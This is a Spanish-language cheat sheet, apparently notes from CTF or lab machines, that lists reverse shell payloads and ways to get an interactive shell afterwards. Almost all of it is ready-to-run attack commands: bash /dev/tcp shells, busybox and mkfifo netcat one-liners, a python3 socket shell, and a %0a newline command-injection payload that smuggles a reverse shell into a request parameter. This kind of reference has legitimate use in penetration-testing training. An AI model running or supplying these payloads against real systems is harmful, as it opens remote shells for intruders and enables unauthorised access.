# Reverse shells — payloads y shell interactiva

Payloads de reverse shell y estabilización a shell interactiva.

## 2. Reverse shell en Bash

Desde la víctima:

```
/bin/bash -i >& /dev/tcp/<IP_LOCAL>/<PUERTO> 0>&1
```

En una URL hay que codificarlo (`%26` = `&`, `%2F` = `/`):

```
cmd=bash -c "sh -i >%26 %2Fdev%2Ftcp%2F<IP_LOCAL>%2F<PUERTO> 0>%261"
```

**Con `busybox nc`** (víctimas mínimas, como en **Monitor silencioso**):

```
busybox nc <IP_LOCAL> <PUERTO> -e bash
```

**Con `nc` + mkfifo** (si `nc` no soporta `-e`, como en **Domino**):

```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <IP_LOCAL> <PUERTO> >/tmp/f
```

**Con `python3`** (sin necesidad de `nc` en la víctima):

```
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP_LOCAL>",<PUERTO>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'
```

### Command injection con salto de línea (`%0a`)

Cuando un campo se pasa a un comando de shell y filtran `;`, `|` o `&`, el **newline URL-encoded** (`%0a`) termina el primer comando y lanza el siguiente (patrón de **Monitor silencioso**):

```
target=1.1.1.1%0abusybox+nc+<IP_LOCAL>+<PUERTO>+-e+bash
```

- Ojo: el `%0a` **no se debe codificar dos veces** si ya lo escribes codificado en la petición.
- Primero validar con algo inocuo: `target=127.0.0.1%0awhoami`.
- También funciona en parámetros de tipo IP que solo validan el prefijo (`127.0.0.1%0a...`).

## 4. Shell interactiva desde cualquier reverse shell

```
SHELL=/bin/bash script -q /dev/null
```

`Ctrl+Z` y recuperar la sesión:

```
stty raw -echo && fg
```

Activar `Ctrl+L` (limpiar) y el borrado de línea:

```
export TERM=xterm
```
